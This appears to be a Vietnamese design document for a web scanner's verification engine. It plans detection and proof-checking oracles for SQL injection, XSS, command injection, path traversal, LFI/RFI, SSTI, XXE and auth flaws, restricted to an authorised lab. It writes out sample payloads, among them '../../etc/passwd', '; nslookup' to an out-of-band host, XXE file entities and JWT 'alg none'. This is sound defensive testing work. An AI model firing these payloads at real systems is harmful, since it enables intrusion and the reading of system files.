# Verifier: thuật toán phát hiện + xác minh cho từng mục

> Mỗi mục có 3 phần: **Phát hiện** (ai làm, cách sinh ứng viên `suspected`), **Xác minh** (oracle, điều kiện kết luận `verified`), **Nguồn** (phương pháp lấy từ đâu).
> Nguyên tắc chung mọi mục: oracle phải **xác định** (kết quả đoán trước được), **không trùng hợp được** (dùng nonce ngẫu nhiên), và **chỉ đọc/an toàn** (không ghi, xóa, hay làm sập). Mọi payload chỉ chạy trên lab được phép.
> Chỉ có **2 đường**: **A = script WebProof + Verifier** (11 mục sâu, một quy trình chung, chia 2 đợt code), **B = ZAP quét bề mặt** (8 mục). Dù ứng viên từ đâu, Verifier xác minh như nhau.

---

## A. WebProof làm sâu (script phát hiện + Verifier) — 11 mục
> Cùng MỘT quy trình cho cả 11 mục: script sinh ứng viên → Verifier chạy oracle → verified/suspected/refuted. Chỉ khác **thứ tự code**: SQLi, XSS làm cho bán kết; 9 mục còn lại làm sau. Phương pháp không khác nhau.

### Nhóm bán kết

### 1. SQL Injection
**Phát hiện (script):** với mỗi tham số, gửi probe phá cú pháp (`'`, `"`, `)`, `;`) và so phản hồi với baseline. Lộ thông báo lỗi DB, hoặc phản hồi đổi khác → ứng viên `suspected`.

**Xác minh — thử lần lượt oracle mạnh trước, dừng khi có một cái khẳng định:**
1. **UNION + marker** (mạnh nhất): sinh nonce ngẫu nhiên `WP<hex>`, tách đôi `a|b`, bơm `UNION SELECT` buộc CSDL **nối chuỗi** trả `a‖b`. Thử số cột 1..N và từng vị trí cột. DB khác nhau nên thử cả `'a'||'b'` (SQLite/PG/Oracle) và `CONCAT('a','b')` (MySQL). **Verified** khi nonce xuất hiện nguyên trong phản hồi — chuỗi này chỉ có nếu truy vấn của ta chạy.
2. **Boolean vi sai:** gửi cặp điều kiện TRUE (`AND 1=1`) và FALSE (`AND 1=2`). **Verified** khi hai phản hồi khác nhau **ổn định** (so độ tương đồng nội dung, không so độ dài cứng; lặp lại cả TRUE lẫn FALSE để loại trang động), và TRUE ≈ baseline.
3. **Time-based:** gửi `SLEEP(k)` với k ngẫu nhiên (vd 3s và 6s). **Verified** khi độ trễ tăng đúng theo k qua nhiều lần đo (hồi quy, loại nhiễu mạng). Chỉ dùng khi UNION/boolean thất bại.

**Verdict:** có 1 oracle khẳng định → `verified`. Chỉ error-based mà không oracle nào xác nhận → `unconfirmed` (giữ `suspected`). Không dấu hiệu gì → `refuted`.
**Nguồn:** sqlmap (các kỹ thuật boolean/union/time), OWASP WSTG-INPV-05.

### 2. Cross-Site Scripting
**Phát hiện (script):** chèn marker vô hại duy nhất vào tham số, kiểm tra nó có **phản chiếu** vào HTML không. Có → `suspected`. Ghi lại **ngữ cảnh** phản chiếu (trong body, trong thuộc tính, trong `<script>`, trong `href`).

**Xác minh — chạy thật trong trình duyệt headless (điểm sửa so với prototype):**
1. Sinh payload theo ngữ cảnh, gắn nonce, payload khi chạy sẽ **ghi nonce vào một biến toàn cục** (ví dụ gọi một hàm để set `window.__wp = nonce`).
2. Mở trang bằng trình duyệt headless, để JS chạy.
3. **Verified** khi đọc lại thấy biến toàn cục đúng bằng nonce — tức trình duyệt **thực thi** payload, không chỉ hiển thị.
4. Phản chiếu nhưng không chạy: nếu bị escape (`&lt;`) → `refuted`. Nếu không escape nhưng bị CSP/nằm trong `<textarea>` chặn → `unconfirmed`.

**Nguồn:** OWASP WSTG-INPV-01/02; cơ chế "verify execution" đúng nghĩa (thứ Kaya Algorithm 2 thiếu).

---

### Nhóm sau bán kết (cùng quy trình, code sau)

### 3. Command Injection
**Phát hiện:** chèn ký tự nối lệnh (`;`, `|`, `&&`, `` ` ``, `$()`) + lệnh vô hại; ZAP rule 90020 cũng sinh ứng viên.
**Xác minh:** (1) **Time-based** — `; sleep k`, độ trễ khớp k nhiều lần → verified (dùng chung bộ đo với SQLi time). (2) **OOB** — `; nslookup <nonce>.oob.lab` , listener nhận truy vấn mang nonce → verified. In-band: lệnh in chuỗi biết trước ra phản hồi.
**Nguồn:** commix; WSTG-INPV-12.

### 4. Directory Traversal + 5. Local File Inclusion
**Phát hiện:** payload `../../etc/passwd`, `....//`, mã hóa `%2e%2e%2f`; ZAP rule 6.
**Xác minh (oracle nội dung biết trước):** **verified** khi phản hồi chứa mẫu cố định của file đích, ví dụ regex `root:.*:0:0:` của `/etc/passwd`, hoặc `[extensions]` của `win.ini`. LFI thêm oracle `php://filter/...base64` rồi giải mã ra đúng đầu file PHP.
**Nguồn:** WSTG-ATHZ-01, PayloadsAllTheThings.

### 6. Remote File Inclusion
**Phát hiện:** `?page=http://<nonce>.oob.lab/x`.
**Xác minh (OOB):** server lab của ta nhận request mang nonce → chứng tỏ đích đi lấy file ngoài → verified. Nếu file trả về chứa marker và marker in ra phản hồi thì càng chắc.
**Nguồn:** WSTG-INPV-11.

### 6b. SSTI (Server-Side Template Injection)
**Phát hiện:** chèn `{{a*b}}` / `${a*b}` với a, b ngẫu nhiên; ZAP rule 90035/90036.
**Xác minh (oracle toán học):** **verified** khi phản hồi chứa đúng **tích a×b** (ví dụ `{{4817*2903}}` → `13983751`). Con số này chỉ xuất hiện nếu template engine thật sự tính biểu thức ta chèn — rất xác định, không trùng hợp được.
**Nguồn:** tplmap; WSTG-INPV-18.

### 7. XXE
**Phát hiện:** gửi XML có external entity vào endpoint nhận XML; ZAP rule 90023.
**Xác minh:** (1) **In-band** — entity `SYSTEM "file:///etc/passwd"`, phản hồi chứa mẫu `/etc/passwd` → verified (dùng lại oracle nội dung). (2) **Blind OOB** — entity trỏ `http://<nonce>.oob.lab`, listener nhận → verified.
**Nguồn:** WSTG-INPV-07. (Billion Laughs tuyệt đối không chạy: gây DoS.)

### 8. Session Fixation
**Phát hiện:** cần module Auth. Đặt trước một session ID, đăng nhập.
**Xác minh:** **verified** khi session ID **không đổi** sau khi đăng nhập thành công (so ID trước/sau). Đây là oracle so sánh trạng thái, rất xác định.
**Nguồn:** WSTG-SESS-03.

### 9. IDOR (Broken Access Control ngang/dọc)
**Phát hiện:** cần 2 phiên user A, B. Lấy một tài nguyên của A (ví dụ `/order?id=A1`).
**Xác minh:** dùng **phiên B** gọi đúng tài nguyên của A. **Verified** khi B nhận đúng nội dung riêng của A (so với bản A tự lấy). Dọc: phiên user thường gọi được endpoint admin.
**Nguồn:** WSTG-ATHZ-04.

### 10. Broken Authentication
**Phát hiện/Xác minh (nhiều oracle rời):**
- **User enumeration:** phản hồi/thời gian khác nhau giữa "sai user" và "sai mật khẩu" → verified bằng vi sai.
- **Thiếu khóa (brute-force):** gửi N lần sai liên tiếp mà không bị chặn → verified. **Giới hạn N nhỏ, chỉ trên lab, không dùng wordlist thật.**
- **Default creds:** thử đúng cặp tài liệu DVWA/Juice Shop công bố.
- **JWT:** đổi `alg` sang `none` hoặc dò secret yếu trong danh sách rất ngắn; verified khi token sửa được chấp nhận.
**Nguồn:** WSTG-ATHN, WSTG-SESS.

---

## B. Tám mục ZAP quét bề mặt — "xác minh" bằng quan sát trực tiếp

Mấy mục này không cần gửi PoC khai thác; bằng chứng nằm ngay trong phản hồi, nên trạng thái là **observed** (quan sát được), coi như đã xác minh ở mức phù hợp.

| # | Mục | Phát hiện (ZAP) | Bằng chứng = xác minh |
|---|---|---|---|
| 11 | Security headers thiếu | passive 10038/10035/10020 | Header CSP/HSTS/X-Frame vắng mặt trong response |
| 12 | Directory listing | active | Trang chứa "Index of /" |
| 13 | Thư viện JS lỗi thời | passive 10003 | Phiên bản thư viện khớp CVE đã biết |
| 14 | Lộ lỗi/stack trace | passive 90022 | Phản hồi chứa stack trace, path hệ thống |
| 15 | CSRF (thiếu token) | 10202 | Form đổi trạng thái không có anti-CSRF token |
| 16 | Open redirect | active 20019 | Header `Location` trỏ đúng domain nonce ta chèn |
| 17 | CRLF | active 40003 | Header ta chèn (có nonce) xuất hiện trong response header |
| 18 | Buffer Overflow | active 30001 | Chỉ `suspected`: input dài → 500/sập. Không xác minh an toàn được |

---

## C. Mục không phải xác minh lỗ hổng

| # | Mục | Ai | Ghi |
|---|---|---|---|
| 19 | Port Scanning | Recon (Nmap) | Liệt kê port/service mở. Quan sát, không phải lỗ hổng |
| 20 | (Buffer Overflow đã ở #18) | | |

*(Privilege Escalation, MitM, DoS đã loại khỏi phạm vi — xem `04-danh-muc-kiem-thu.md`.)*

---

## Bảng tổng: trạng thái mục tiêu mỗi mục

| Nhóm | Mục | Phát hiện | Loại oracle | Verdict đích |
|---|---|---|---|---|
| A | SQLi, XSS (bán kết) | script | union/boolean/time; browser-exec | verified |
| A | CmdI, Traversal, LFI, SSTI (sau) | script | nội dung biết trước / time / tích số | verified |
| A | RFI, XXE(blind) (sau) | script | OOB callback | verified |
| A | Session Fixation, IDOR, Broken Auth (sau) | script + Auth | so sánh trạng thái/phiên | verified |
| B | 8 mục bề mặt | ZAP | quan sát phản hồi | observed |
| B | Buffer Overflow | ZAP | — | suspected (không xác minh an toàn) |
| C | Port Scanning | Recon | — | observed |

**Thứ tự code:** SQLi, XSS (bán kết) → CmdI, Traversal/LFI, SSTI (oracle rẻ, dùng lại hạ tầng) → dựng OOB listener cho RFI/XXE → dựng module Auth cho Session Fixation/IDOR/Broken Auth. Mục C bật rule ZAP là có ngay.
